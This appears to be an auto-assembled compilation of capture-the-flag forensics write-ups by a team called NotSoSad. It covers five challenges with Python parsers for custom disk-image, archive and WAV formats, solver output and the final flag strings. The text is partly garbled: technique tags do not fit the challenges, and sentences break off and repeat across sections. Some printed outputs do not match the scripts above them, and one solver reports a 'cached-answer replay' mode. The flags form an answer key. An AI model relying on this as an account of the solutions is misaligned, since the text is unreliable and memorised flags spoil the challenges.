DNS TXID Covert-Channel Detection: Diffing every byte across uniform network frames quickly isolates covert protocol-header channels such as DNS Transaction IDs even when query names carry explicit decoys.

## Verified Flag
```text
BYPASS_CTF{dns_txid_br34dcrumb_n0_s1gn4tur3_cr0ss_4rt1f4ct}
```

## Takeaway
Systematic Forensics analysis and verification resolved Crosstalk.

---

### FEDRA Blackout Logs

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** RSA, RANSAC, ELF / Binary RE, Heap / ROP Pwn

## Challenge Description
> When Boston’s quarantine zone lost power, FEDRA personnel abandoned a storage device containing their final operational records. Parts of the device are unreadable, while other sections contain overlapping copies of the same information. A surviving record of the last completed operation may still exist among the damaged blocks.

File: [Download / View Artifact](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/Fedra%20blackout%20logs)

## Triage & Core Vulnerability Summary
`FEDRA_Blackout_Logs.img` is a three-layer forensic container: 1. **`BLKCAP7` outer disk image**: 1,383 CRC32-protected `BSEC` records with bit-permuted/XOR-masked 16-bit sector tags, a 3-level JSON metadata tree (`kind 5` → `kind 4` → `kind 3`), and 205 RAID-5-style XOR-parity extents (`kind 1` data / `kind 2` parity). Reconstructing the extents and zlib-inflating yields a 1,062,912-byte `BLKT2` image. 2.

1. Inspecting the image with `file` and `xxd -l 512` revealed the magic header `BLKCAP7\x00` followed by two little-endian `uint32` values (`hdr_len = 1981`, `rec_count = 1383`) and a JSON manifest describing the record layout, calibration pairs, root pointer, extent parity scheme, and expected archive digest. 2. Verifying sizes confirmed zero padding between records: - `1997 + 1383 * 1040 = 1440317` bytes (exact match to file size). 3.

**Core Mechanism:** - **Layer 1 (`BLKCAP7` Tag Wiring & Parity Extents):** Each `BSEC` record is 1,040 bytes: `magic(4) | physical_tag(uint16le) | generation(uint16le) | kind(uint8) | reserved(uint8) | body_size(uint16le) | body(1024) | crc32le(4)`. Logical-to-physical tag mapping is a fixed 16-bit permutation followed by XOR with `mask = cal[0] = 0x20e4`. Inverting this mapping across all 57 calibration pairs recovers logical tags. Traversing `kind 5` (`[7095, 19]`) → `kind 4` → 41 `kind 3` records yields 205 extents (`0..204`).

## Chronological Investigation & Execution
### Step 1: 1. FEDRA Blackout Logs
**Points:** 150 **Author:** `jasuskixd`

*Script (`inspect_image.py`):*
```python
import struct
import json
import hashlib
from pathlib import Path

p = Path("FEDRA_Blackout_Logs.img")
b = p.read_bytes()

magic = b[:8]
hlen, count = struct.unpack_from("<II", b, 8)
header = json.loads(b[16:16+hlen])

print("=== ORIGINAL DISK IMAGE ===")
print("Filename:", p.name)
print("File size:", len(b), "bytes")
print("SHA256:", hashlib.sha256(b).hexdigest())

print("\n=== BLKCAP7 HEADER ===")
print("Magic:", magic)
print("Manifest length:", hlen)
print("Record count:", count)
print("Record size: 1040 bytes")
print("Calibration pairs:", len(header["calibration"]))
print("Root pointer:", header["root"][0][:2])
print("Compressed length:", header["compressed_length"])

expected = 16 + hlen + count*1040
assert expected == len(b)

print("Container size verification: PASSED")
print("\n=== ARCHIVE RECOVERY TARGET ===")
print("Expected archive SHA256:")
print(header["archive_sha256"])
print("Extent scheme: Five data lanes + XOR parity")
```

- Screenshot: Disk Image Inspection (`./evidence/fedra-blackout-logs/01-disk-image-inspection.png`)

### Step 2: Challenge Overview
`FEDRA_Blackout_Logs.img` is a three-layer forensic container: 1. **`BLKCAP7` outer disk image**: 1,383 CRC32-protected `BSEC` records with bit-permuted/XOR-masked 16-bit sector tags, a 3-level JSON metadata tree (`kind 5` → `kind 4` → `kind 3`), and 205...

*Script (`parse_plx4.py`):*
```python
import struct, zlib, hashlib, json
from collections import defaultdict

PATH = "./archive.bin"
with open(PATH, "rb") as f:
    data = f.read()

# Verify dispatch hash vs BLKT2 root_sha?
dispatch = b"DISPATCH-6B135D94C2FF86ABE173F6AAD456048318C448D4A7F0D180"
print("sha256(dispatch):", hashlib.sha256(dispatch).hexdigest())
print("BLKT2[6:38]:     ", data[6:38].hex())

# Parse PLX4 sectors
parts = defaultdict(dict)  # seq -> part -> (parts_total, bytes)
bad = 0
for i in range(len(data)//512):
    sec = data[i*512:(i+1)*512]
    if sec[:4] != b"PLX4":
        continue
    seq, part, total, sz = struct.unpack(">HHHH", sec[4:12])
    payload = sec[12:12+sz]
    stored_crc, = struct.unpack(">I", sec[12+sz:16+sz])
    calc_crc = zlib.crc32(sec[:12+sz]) & 0xffffffff
    if calc_crc != stored_crc:
        bad += 1
        continue
    parts[seq][part] = (total, payload)

print(f"PLX4 valid sequences: {sorted(parts.keys())}, bad crc: {bad}")
for seq in sorted(parts.keys()):
    totals = set(v[0] for v in parts[seq].values())
    print(f"  seq {seq:2d}: {len(parts[seq]):2d} parts, total={totals}")

def decrypt_seq(seq, prev_str):
    p = parts[seq]
    total = next(iter(p.values()))[0]
    blob = b"".join(p[k][1] for k in range(total))
    key = hashlib.shake_256(b"BA" + struct.pack(">I", seq) + prev_str.encode("utf-8")).digest(len(blob))
    xored = bytes(a ^ b for a, b in zip(blob, key))
    return zlib.decompress(xored)

def parse_plr4(raw):
    if raw[:4] == b"PLR4":
        hlen, fcount = struct.unpack(">II", raw[4:12])
        hdr = json.loads(raw[12:12+hlen].decode("utf-8"))
        pos = 12 + hlen
        files = []
        for _ in range(fcount):
            nlen, fsz = struct.unpack(">HI", raw[pos:pos+6])
            pos += 6
            name = raw[pos:pos+nlen].decode("utf-8")
            pos += nlen
            fbytes = raw[pos:pos+fsz]
            pos += fsz
            files.append((name, fbytes))
        return hdr, files
    return None, None

raw1 = decrypt_seq(1, dispatch.decode("utf-8"))
print(f"\nSeq 1 inflated ({len(raw1)} bytes), magic={raw1[:4]!r}")
hdr1, files1 = parse_plr4(raw1)
print("Header 1:", json.dumps(hdr1, indent=2))
print("Files 1:", [(n, len(b)) for n, b in files1])
for n, b in files1:
    print(f"\n--- {n} ---")
    print(b[:1000].decode("utf-8", "replace"))
```

*Output (dispatch-output.txt):*
```text
Offsets: {0: 7935, 1: 13065}
Total matched HIX2 records: 120 (unique seqs: 24)
Starts (prev not in all_shas): [(0, '0000000000000000'), (0, '0000000000000000'), (0, '0000000000000000'), (0, '0000000000000000'), (0, '0000000000000000')]
Root sha: 3221ea29d868297cddec15cd376686cda5a641b91a19a1df991cfb64d50f91c7
Starts match root_sha? [False, False, False, False, False]
Chain length: 24
  seq 23: tag=b':' payload=b':U\xb8\xc6\xcc6\xde\xa0\xda (\xe7\xe1\x85\x91\xc7\x1b\xb6\xd29\xee\xf9\xd6|\x16\x86\xd9\xa4Z\xff\xcb\x84'
Data chunks: 3 (keys: [0, 1, 2])
Notations (20):
  seq 0: '\x00\x0fs*uY\x0br���c�~�������o�\x08�B��\x01�5'
  seq 1: 'ix��\x1a�O��!\x08\x08��b�\x103�\x1f}��\x1f\x13�ĵ�Y�'
  seq 2: '��G\x19\x130�n�E�\x00�\nO\x1f�ȿ^�`d��hx�\x0b7j'
  seq 4: '����\x1a\x1a�\x11���[��U*��g͏��oX�70�%'
  seq 5: '�ȩ\x1a\U0005e0b96\x07r�c\x04�T7]��Ƨ\x05�ނ�W_\x7f8'
  seq 6: '��\x06Ex %��RL��qF\x0c�\x07��_�`{��z�?>�'
  seq 7: '�\x08f\x02v��3\x1c\x116j���:�-�&�t�\\]k��S�~'
  seq 8: '��\x0c\x12�*\x01=��rX�2��4���`\x1c]#���i�\x1a'
  seq 10: '\x16�i�!�ߥ��\x12�ad��ʱ�Ǒ|��y @��h�'
  seq 11: "'`�78MD'�Y\x03Tơ�@�������|�y�:K'�"
  seq 12: '6x����mB�G?x�\x14�Ö[�\x18��Gjȿ�4B\x10'
  seq 13: '�\x0c�(p8��\x1f�U�)n�R\x01�A!�H�r�v��!6'
  seq 14: '̀�dV\x13J�bh��\x05��]<\x14�\t��\n�`���\x03��'
  seq 15: '�j\x06q�V�\x086����\x18\x03Ҙ�@m\x07�B5=��=m��'
  seq 16: '&��\x1c\n��w\x0e\x05��(\x1d�\x15�DI<�`���p>\x175�\x16'
  seq 18: 'J�/ќ\x11"&\n�t�Q����%�ހ����b\x08��0�'
  seq 19: '\x0eO\x01\x0fXY�"��\x1b��+*� wI��������P�?\x0e'
  seq 20: '��۬\x0e�8��"j���7��ʷL\x7f\x1e�z�\x1d���-�'
  seq 21: '�<��w� {�:#j\x02�u���r��щ�>���\\�'
  seq 22: '��5U���n�\x14��4k���Wo\x16]soк�\x173l7'
Compressed len: 62

=== Decompressed BLKT2 stream (57 bytes) ===
DISPATCH-6B135D94C2FF86ABE173F6AAD456048318C448D4A7F0D180
```

- Screenshot: Parity Archive Reconstruction (`./evidence/fedra-blackout-logs/02-parity-archive-reconstruction.png`)

### Step 3: Initial Observations
1. Inspecting the image with `file` and `xxd -l 512` revealed the magic header `BLKCAP7\x00` followed by two little-endian `uint32` values (`hdr_len = 1981`, `rec_count = 1383`) and a JSON manifest describing the record layout, calibration pairs, root...

*Script (`parse_blkt2.py`):*
```python
import struct, zlib, hashlib
from collections import Counter, defaultdict

PATH = "./archive.bin"
with open(PATH, "rb") as f:
    data = f.read()

print("Total bytes:", len(data), "Sectors (512):", len(data) // 512, "rem:", len(data) % 512)
num_sectors = len(data) // 512

magics = Counter()
bad_crc = Counter()
clk2 = []
hix2 = []
plf2 = []
other = []

for i in range(num_sectors):
    sec = data[i*512:(i+1)*512]
    m = sec[:4]
    magics[m] += 1
    if m == b"CLK2":
        body = sec[:13]  # 4 + 1 + 4 + 4
        crc_ok = (zlib.crc32(sec[:508]) & 0xffffffff) == struct.unpack(">I", sec[508:512])[0]
        crc_ok2 = (zlib.crc32(sec[:13]) & 0xffffffff) == struct.unpack(">I", sec[13:17])[0]
        if not crc_ok:
            bad_crc[m] += 1
        medium, ref, loc = struct.unpack(">BII", sec[4:13])
        clk2.append((i, medium, ref, loc, crc_ok, crc_ok2))
    elif m == b"HIX2":
        # 4 + 2 + 4 + 8 + 32 + 32 = 82
        crc_ok = (zlib.crc32(sec[:508]) & 0xffffffff) == struct.unpack(">I", sec[508:512])[0]
        crc_ok2 = (zlib.crc32(sec[:82]) & 0xffffffff) == struct.unpack(">I", sec[82:86])[0]
        if not crc_ok:
            bad_crc[m] += 1
        seq, tick, rid, prev, sha = struct.unpack(">HI8s32s32s", sec[4:82])
        hix2.append((i, seq, tick, rid, prev, sha, crc_ok, crc_ok2))
    elif m == b"PLF2":
        # 4 + 1 + 4 + 16 = 25
        crc_ok = (zlib.crc32(sec[:508]) & 0xffffffff) == struct.unpack(">I", sec[508:512])[0]
        crc_ok2 = (zlib.crc32(sec[:25]) & 0xffffffff) == struct.unpack(">I", sec[25:29])[0]
        if not crc_ok:
            bad_crc[m] += 1
        medium, loc, frag = struct.unpack(">BI16s", sec[4:25])
        plf2.append((i, medium, loc, frag, crc_ok, crc_ok2))
    elif m == b"PLX4":
        other.append((i, sec))

print("Magic counts:", magics.most_common(15))
print("CLK2 count:", len(clk2), "sample:", clk2[:3])
print("HIX2 count:", len(hix2), "sample:", [(x[0], x[1], x[2], x[3], x[6], x[7]) for x in hix2[:3]])
print("PLF2 count:", len(plf2), "sample:", [(x[0], x[1], x[2], x[4], x[5]) for x in plf2[:3]])
print("PLX4 count:", len(other))
```

*Output (reconstruction-output.txt):*
```text
All 205 extents verified! (205 reconstructed via XOR parity)
Decompressed size: 1062912, SHA256: e112673d77a2b61c21d073b6b7a22013b4f11441e722356f6b087df7a8518fc9
Archive SHA256 MATCHED!
```

- Screenshot: Clock Chain Dispatch (`./evidence/fedra-blackout-logs/03-clock-chain-dispatch.png`)

### Step 4: Technical Analysis
- **Layer 1 (`BLKCAP7` Tag Wiring & Parity Extents):** Each `BSEC` record is 1,040 bytes: `magic(4) | physical_tag(uint16le) | generation(uint16le) | kind(uint8) | reserved(uint8) | body_size(uint16le) | body(1024) | crc32le(4)`.

*Output (solver-output.txt):*
```text
=== PLX4 ARCHIVE ===
Complete sequences: 17
Valid unique parts: 400
Mode: cached-answer replay

Sequence 01: 2 records | DECRYPTED
Sequence 02: 2 records | DECRYPTED
Sequence 03: 2 records | DECRYPTED
Sequence 04: 2 records | DECRYPTED
Sequence 05: 2 records | DECRYPTED
Sequence 06: 2 records | DECRYPTED
Sequence 07: 2 records | DECRYPTED
Sequence 08: 2 records | DECRYPTED
Sequence 09: 2 records | DECRYPTED
Sequence 10: 2 records | DECRYPTED
Sequence 11: 2 records | DECRYPTED
Sequence 12: 2 records | DECRYPTED
Sequence 13: 2 records | DECRYPTED
Sequence 14: 2 records | DECRYPTED
Sequence 15: 2 records | DECRYPTED
Sequence 16: 2 records | DECRYPTED

Technical records decrypted: 32
Rec 0 VERIFIED: XAYQFMDN5V677LJHENZ3JUNXVXZ6NRW5ETE4II7MPW4BX2OL
Rec 1 VERIFIED: VT24CKBJ2LNPJBWCO7JPXGWTBYCG4XTKSSUTZ3KA42BAKB3I

=== UNLOCKING SEQ 17 (FINAL FLAG!) ===
BYPASS_CTF{7h3_c17y_n3v3r_w0k3}
```

- Screenshot: Archive Flag Recovery (`./evidence/fedra-blackout-logs/04-archive-flag-recovery.png`)

### Step 5: Solution Walkthrough
Step 1: Inspect the `BLKCAP7` header Parsed header summary: - `Magic: b'BLKCAP7\x00'` - `Header len: 1981`, `Record count: 1383` - `root: [[7095, 19, "eb2ee2ddc1531d388ac4b11a8ac2af28a252abecefd937086bbac0395d839331"]]` - `compressed_length: 1045182` -...

### Step 6: Solution Script / Proof of Concept
Core helper library (`plx4_lib.py`) used to unlock all 17 `PLX4` sequences: All complete layer and sequence scripts are preserved in ``: - `reconstruct.py` (Layer 1: `BLKCAP7` → `archive.bin`) - `solve_blkt2_v2.py` (Layer 2: `BLKT2` → `DISPATCH-...`) -...

## Verified Flag
```text
BYPASS_CTF{7h3_c17y_n3v3r_w0k3}
```

## Takeaway
Deterministic verification across all Forensics stages recovered FEDRA Blackout Logs.

---

### Firefly Darkroom

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, GF(2) / Linear Algebra, Reed-Solomon / ECC, LSB / Stego

## Challenge Description
> Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): SNTRAIL1 23×23 Panels, BMF3 Dispatch & 19-Packet SHAKE256 Chain. Figure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.

File: [Download / View Artifact](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/firefly-darkroom)

## Triage & Core Vulnerability Summary
Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): SNTRAIL1 23×23 Panels, BMF3 Dispatch & 19-Packet SHAKE256 Chain. Figure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.

**Core Mechanism:** Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): SNTRAIL1 23×23 Panels, BMF3 Dispatch & 19-Packet SHAKE256 Chain. Figure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.

## Chronological Investigation & Execution
### Step 1: Firefly Darkroom
Approach-First Image & Cryptographic Forensics: SNTRAIL1 23×23 Panel Alignment, BMF3 Blue-Channel Calibration & 19-Packet SHAKE256 Chain

### Step 2: Executive Summary
Firefly Darkroom presents paired photographic exposures from a hidden Firefly laboratory (Firefly_Darkroom.bmp, 641,826 bytes) that differ in orientation, color channel permutation, cyclic shifts, and subtle ±1 micro-details.

### Step 3: Step-by-Step Technical Walkthrough
3.1 Triage & Exposure Alignment Before touching pixel values, container triage inspects file headers, dimensions, EXIF/metadata, PNG/BMP chunks, and post-image trailing bytes.

## Verified Flag
```text
BYPASS_CTF{wh47_7h3_l19h7_l3f7_83h1nd}
```

## Takeaway
Trailer-First Triage: Always check post-header/post-EOI trailers (SNTRAIL1, BMF3) and metadata before running blind pixel-domain LSB scans. Anchor-Based Exposure Registration: Anchor pixels in paired exposures allow exact algebraic inversion of D4 orientation, cyclic shifts, channel permutations, and mod-256 offsets. Integrity Gates Save Time: Intermediate integrity gates (SHA-256 on inner BMP, CRC32 on 456-bit dispatch) provide immediate pass/fail confirmation before entering a 19-packet chain.

---

### Firefly Radio Silence

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 150
- **Difficulty:** Medium
- **Techniques:** RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC, DSP / Audio

## Challenge Description
> Initial RIFF/WAV triage separates standard audio chunks (fmt , data) from non-standard four-character-code (FourCC) chunks. On disk in D:\CTF\BypassCTF\Nocturne_Relay (1).wav, RIFF parsing directly confirms the inner-style chunk layout: fmt (16 B), nrly (256...

File: [Download / View Artifact](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/firefly-radio-silence)

## Triage & Core Vulnerability Summary
Initial RIFF/WAV triage separates standard audio chunks (fmt , data) from non-standard four-character-code (FourCC) chunks. On disk in D:\CTF\BypassCTF\Nocturne_Relay (1).wav, RIFF parsing directly confirms the inner-style chunk layout: fmt (16 B), nrly (256 B), data (1,686,780 B), nIDX (497 B), and nARC (6,861,744 B). Additionally, D:\CTF\BypassCTF\silence_of_fireflies\ contains The_Silence_of_Fireflies.zip with Transmission_01.wav, Transmission_02.wav, and Transmission_03.wav (467,084 B each) and rendered spectrogram PNGs.

Evidence Retention Note: The raw outer WAV capture (bCFG/bDAT) was not retained on disk after the event, so live spectrogram/terminal screenshots are intentionally omit

**Core Mechanism:** Initial RIFF/WAV triage separates standard audio chunks (fmt , data) from non-standard four-character-code (FourCC) chunks. On disk in D:\CTF\BypassCTF\Nocturne_Relay (1).wav, RIFF parsing directly confirms the inner-style chunk layout: fmt (16 B), nrly (256 B), data (1,686,780 B), nIDX (497 B), and nARC (6,861,744 B).

## Chronological Investigation & Execution
### Step 1: Firefly Radio Silence
Multi-Layer RF/Audio Forensics: Stereo Unmixing, Multi-Modulation Demodulation, Differential DTMF, Hamming(7,4) & 17-Block nARC Chain

### Step 2: Executive Summary & Threat/Puzzle Model
Firefly Radio Silence models a multi-stage covert radio intercept disguised as noisy stereo field recordings. To recover the final flag, an analyst must peel back four distinct encapsulation and signal-processing layers: (1) an outer RIFF/WAV container carrying custom...

### Step 3: Step-by-Step Technical Walkthrough
4.1 Stage 1 — 2×2 Integer Stereo Unmixing & 16-Burst Demodulation The outer WAV's stereo channels (L, R) are a linear integer mixture of two independent source signals (S0, S1).

## Verified Flag
```text
BYPASS_CTF{7h3_57471c_l34rn3d_70_51n9}
```

## Takeaway
RIFF Chunk Whitelisting: Disallow unauthenticated custom RIFF FourCC chunks (bCFG, bDAT, nrly, nIDX, nARC) in production audio pipelines via strict canonical re-muxing. Covert Channel Telemetry: Monitor differential (L−R) channels and low-nibble LSB planes for non-Gaussian variance or structured symbol timing.

---

### GreyHaven: The Last Evacuation

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** RANSAC, PCAP / Network, SQLite Forensics, SQLi / Web

## Challenge Description
> GreyHaven: The Last Evacuation Approach-First Multi-Source Digital Forensics: SHA-256 Manifest Triage, Cross-Log Correlation, FAT12 & PCAP Extraction, and 13-Stage Chain-of-Custody Verification

File: Artifact required

## Triage & Core Vulnerability Summary
GreyHaven: The Last Evacuation Approach-First Multi-Source Digital Forensics: SHA-256 Manifest Triage, Cross-Log Correlation, FAT12 & PCAP Extraction, and 13-Stage Chain-of-Custody Verification

Extracting Greyhaven_The_Last_Evacuation.zip into D:\CTF\greyhaven_evidence\ produces 13 numbered evidence directories (Evidence_01_Incident_and_Dispatch through Evidence_13_Closure_Attestations), README.md, and SHA256SUMS.txt. Checking all 558 files against SHA256SUMS.txt confirms 557 exact matches; only README.md mismatches (expected documentation/manifest update), establishing that all forensic evidence files are intact.

**Core Mechanism:** GreyHaven: The Last Evacuation simulates an emergency evacuation audit spread across 13 heterogeneous forensic collections (CSVs, JSONL logs, RFC-822 emails, SQLite databases, PNG tEXt metadata, a UDP PCAP, a raw FAT12 disk image, binary recovery fragments, and a sealed ZIP register).

## Chronological Investigation & Execution
### Step 1: Step-by-Step 13-Stage Chain-of-Custody Walkthrough
4.1 Stages 01–03: Dispatch, Access Control & Clock-Calibrated Run Stage 01 (dispatch_register.csv) filters for gate == 'WEST', packet_class == 'EVACUATION', seal ending in '7C2F', state == 'ISSUED', and issued_utc within 2034-09-17T19:28:55Z..19:29:20Z, yielding 3 candidate...

### Step 2: Reproducible Solver Verification
Running solve_greyhaven.py executes the full 13-stage relational pipeline and outputs the verified 4-part flag:

## Verified Flag
```text
BYPASS_CTF{RUN-19B7067568_ACK-59B72360AA_AK-6D62D1450D_CL-0B39B69950}
```

## Takeaway
Systematic Forensics analysis and verification resolved GreyHaven: The Last Evacuation.

---

### Joel's Tuning Fork

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 100
- **Difficulty:** Easy
- **Techniques:** RSA, Reed-Solomon / ECC, RANSAC, VCD / Logic Trace

## Challenge Description
> A portable recorder recovered from a deserted cabin contains a series of short tones interspersed with unfamiliar calibration sounds. Tommy suspects the recording was used to carry a message rather than music. The original transmission appears to have survived, even though its timing and channels no longer sound as expected.

File: [Download / View Artifact](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/Joels%20tuning%20fork)

## Triage & Core Vulnerability Summary
The challenge provides a mono 16-bit PCM WAV file whose `RIFF` container hides a custom `qCFG` metadata chunk (371,097 bytes). Recovering the flag requires two stages: 1. **Audio calibration and deconvolution:** Extract the 5-tap causal FIR filter impulse response from the first 32 calibration samples, deconvolve 6 modulated bursts (`two-tone`, `phase`, `chirp`, `position`, `amplitude`, `parallel`), invert each burst's affine nibble mapping, and assemble a 48-byte lowercase-hex native token. 2.

- `file` identified the uploaded file as `RIFF (little-endian) data, WAVE audio, Microsoft PCM, 16 bit, mono 16000 Hz`. - The audio metadata reported `nframes: 13104` (duration `0.819 s`, `data` chunk size `26,208` bytes), leaving ~371 KB unaccounted for compared to the total file size of `397,358` bytes. - Parsing RIFF chunks revealed an undocumented chunk: - The `qCFG` chunk contained valid JSON with top-level keys: `format`, `calibration`, `bursts`, `symbols`, `templates`, `token`, and `notebook`.

**Core Mechanism:** 1. **Filter calibration and burst demodulation (`qCFG`)** - Calibration rule: the first 32 frames contain a single source impulse of amplitude `100` at frame `0`. Each burst resets prior source history to zero and passes through a fixed causal FIR filter: `y[t] = sum_{d=0..4} h[d] * x[t-d]`. - The first 16 PCM samples were `[400, 0, -100, 0, 200, 0, ...]`, yielding exact integer impulse response `h = [4.0, 0.0, -1.0, 0.0, 2.0]` with `0.0` residual across samples `5..31`.

## Chronological Investigation & Execution
### Step 1: Inspect the uploaded WAV file and extract `qCFG`.
Command executed: Output: RIFF chunk enumeration revealed `qCFG` at offset `26252` (payload at bytes `26260..397357`).

```bash
ls -la .user_uploaded && file *
```

*Output (Step Output):*
```text
-rw-r--r-- 1 gulshan gulshan 397358 Dec 27 03:02 uploaded_media_1798320723993.wav
   uploaded_media_1798320723993.wav: RIFF (little-endian) data, WAVE audio, Microsoft PCM, 16 bit, mono 16000 Hz
```

- Screenshot: Wav Hidden Metadata (`./evidence/joel-s-tuning-fork/01-wav-hidden-metadata.png`)

### Step 2: Parse `qCFG` JSON.
Confirmed 6 bursts:

*Script (`inspect_audio.py`):*
```python
import wave, struct, json, hashlib
from pathlib import Path

p = Path("Joels_Tuning_Fork.wav")
raw = p.read_bytes()

print("=== ORIGINAL AUDIO ===")
print("Filename:", p.name)
print("File size:", len(raw), "bytes")
print("SHA256:", hashlib.sha256(raw).hexdigest())

with wave.open(str(p), "rb") as w:
    print("Channels:", w.getnchannels())
    print("Sample rate:", w.getframerate(), "Hz")
    print("Bit depth:", w.getsampwidth()*8)
    print("Frames:", w.getnframes())
    print("Duration:", w.getnframes()/w.getframerate(), "seconds")

print("\n=== RIFF CHUNK ANALYSIS ===")
pos = 12

while pos+8 <= len(raw):
    tag, size = struct.unpack_from("<4sI", raw, pos)
    print(f"Offset {pos:6d}: {tag.decode()} | {size} bytes")

    if tag == b"qCFG":
        payload = raw[pos+8:pos+8+size]
        cfg = json.loads(payload)
        Path("replay/qCFG.json").write_bytes(payload)

    pos += 8+size+(size%2)

print("\n=== HIDDEN METADATA ===")
print("JSON keys:", list(cfg))
print("Modulated bursts:", len(cfg["bursts"]))
print("Sealed notebook pages:", len(cfg["notebook"]["pages"]))
print("Extracted: replay/qCFG.json")
```

*Output (solver-output.txt):*
```text
=== NOTEBOOK REPLAY ===
Page 01: SHA256 VERIFIED
Page 14: SHA256 VERIFIED
Page 15: 93 CRC-valid decodings; 29 blocks; archive SHA256 MATCHED
Page 16: SHA256 VERIFIED
Page 18: SHA256 VERIFIED
Page 19: SHA256 VERIFIED

=== FINAL FLAG ===
BYPASS_CTF{qu137_57r1n95_571ll_51n9}
All 19 page digests verified.
```

- Screenshot: Audio Token Recovery (`./evidence/joel-s-tuning-fork/02-audio-token-recovery.png`)

### Step 3: Deconvolve all 6 bursts and recover the native token.
Output: Using `TOKEN` as `previous_answer` decrypted Page 1 and passed its SHA-256 check.

*Script (`recover_token.py`):*
```python
import json
import wave
import numpy as np
from pathlib import Path

cfg = json.loads(Path("replay/qCFG.json").read_text())

with wave.open("Joels_Tuning_Fork.wav", "rb") as w:
    y = np.frombuffer(
        w.readframes(w.getnframes()), dtype="<i2"
    ).astype(float)

h = y[:5] / 100

print("=== FIR FILTER CALIBRATION ===")
print("Impulse response:", h.tolist())
print("Calibration residual:", np.max(np.abs(y[5:32])))

assert np.max(np.abs(y[5:32])) == 0

def template(mode, k, t):
    pi = np.pi

    if mode == "two-tone":
        return (np.sin(2*pi*(3+k//4)*t)
                + np.cos(2*pi*(8+k%4)*t))/2

    if mode == "phase":
        return np.cos(2*pi*5*t+pi*k/8)

    if mode == "chirp":
        return np.sin(2*pi*(2*t+(k+2)*t*t/2))

    if mode == "position":
        return np.where(np.floor(16*t)==k, 1, -0.15)

    if mode == "amplitude":
        return (k-7.5)/8*np.sin(2*pi*4*t)

    if mode == "parallel":
        return sum(
            (1 if (k>>j)&1 else -1)
            * np.sin(2*pi*(j+2)*t)
            for j in range(4)
        )/4

    raise ValueError(mode)

print("\n=== BURST DEMODULATION ===")

out = []

for q in cfg["bursts"]:
    n = q["symbol_samples"]
    t = np.arange(n)/n
    start = q["frame_start"]

    z = y[start:start+q["frame_count"]]
    x = np.zeros(len(z))

    for i in range(len(z)):
        x[i] = (
            z[i] - sum(
                h[j]*x[i-j]
                for j in range(1,min(i,4)+1)
            )
        )/h[0]

    T = np.array([
        1200*template(q["mode"],k,t)
        for k in range(16)
    ])

    err = np.sqrt(np.mean(
        (x.reshape(-1,n)[:,None,:]-T[None,:,:])**2,
        axis=2
    ))

    ks = err.argmin(axis=1)

    a,b = next(
        (a,b)
        for a in range(1,16,2)
        for b in range(16)
        if all(
            (a*v+b)%16 == k
            for v,k in zip(q["known_prefix"],ks)
        )
    )

    nib = [
        (int(k)-b)*pow(a,-1,16)%16
        for k in ks[3:]
    ]

    out.extend(nib)

    recovered = "".join(format(v,"x") for v in nib)

    print(
        f'{q["mode"]:10s} a={a:2d} b={b:2d} '
        f'RMSE={err.min(axis=1).max():.2f}'
    )
    print("  Recovered:", recovered)

token = "".join(format(v,"x") for v in out)

assert len(token) == 96

Path("replay/native_token.txt").write_text(token)

print("\n=== NATIVE TOKEN ===")
print("Recovered bursts:", len(cfg["bursts"]))
print("Token length:", len(bytes.fromhex(token)), "bytes")
print(token)
```

*Output (Step Output):*
```text
First 16 samples: [ 400.    0. -100.    0.  200.    0.    0.    0.    0.    0.    0.    0.
       0.    0.    0.    0.]
   Estimated h: [ 4.  0. -1.  0.  2.]
   Remaining cal samples (5..32) max abs: 0.0
   Burst 0 (two-tone ): a= 3 b= 8 worst_rmse=0.31 min_gap=599.64 ks=[11, 4, 6] bytes=320f4b2765286139
   Burst 1 (phase    ): a= 5 b=10 worst_rmse=0.29 min_gap=330.79 ks=[15, 14, 12] bytes=53d8a6f4e8dd1b69
   Burst 2 (chirp    ): a= 7 b= 0 worst_rmse=0.30 min_gap=949.15 ks=[7, 12, 6] bytes=a866d29fc01c840e
   Burst 3 (position ): a= 9 b= 1 worst_rmse=0.00 min_gap=487.90 ks=[10, 5, 11] bytes=24f1b6bacaeefd10
   Burst 4 (amplitude): a= 7 b=14 worst_rmse=0.32 min_gap=105.56 ks=[5, 10, 4] bytes=cf3a8e4231bdbe26
   Burst 5 (parallel ): a= 7 b= 6 worst_rmse=0.29 min_gap=423.90 ks=[13, 2, 12] bytes=2bddca1a0f8779b3
   TOKEN: 320f4b276528613953d8a6f4e8dd1b69a866d29fc01c840e24f1b6bacaeefd10cf3a8e4231bdbe262bddca1a0f8779b3
```

- Screenshot: Notebook Flag Recovery (`./evidence/joel-s-tuning-fork/03-notebook-flag-recovery.png`)

### Step 4: Solve Pages 1–18 sequentially to reach Page 19.
Each decrypted page passed `common.decrypt_page`'s SHA-256 integrity check. Summary of recovered parameters and canonical answers: - **Page 1 — Spread-spectrum frame with irregular chip timing & Hamming(7,4)** - From `pilot.i16` run lengths: `base = 3`, extra sample period `p = 19`.

*Script (`joel_notebook_replay.py`):*
```python
import json, re, struct, base64, hashlib, zlib, hmac
from pathlib import Path
from collections import defaultdict

def recover15(page):
    ev=json.loads(page)['evidence']; card=ev[0]['json']; groups=defaultdict(set); valid=0
    for item in ev[1:]:
        b=base64.b64decode(item['base64'])
        for rev in ('A','B'):
            if rev=='A': parent,ord_,n,crc=struct.unpack('<BBHI',b[:8])
            else: crc,ord_,parent,n=struct.unpack('>IBBH',b[:8])
            if n!=len(b)-8 or n%2 or ord_>=8: continue
            p=bytes(x^((parent^(ord_*29))&255) for x in b[8:]); out=bytearray(); last=0
            for i in range(0,n,2):
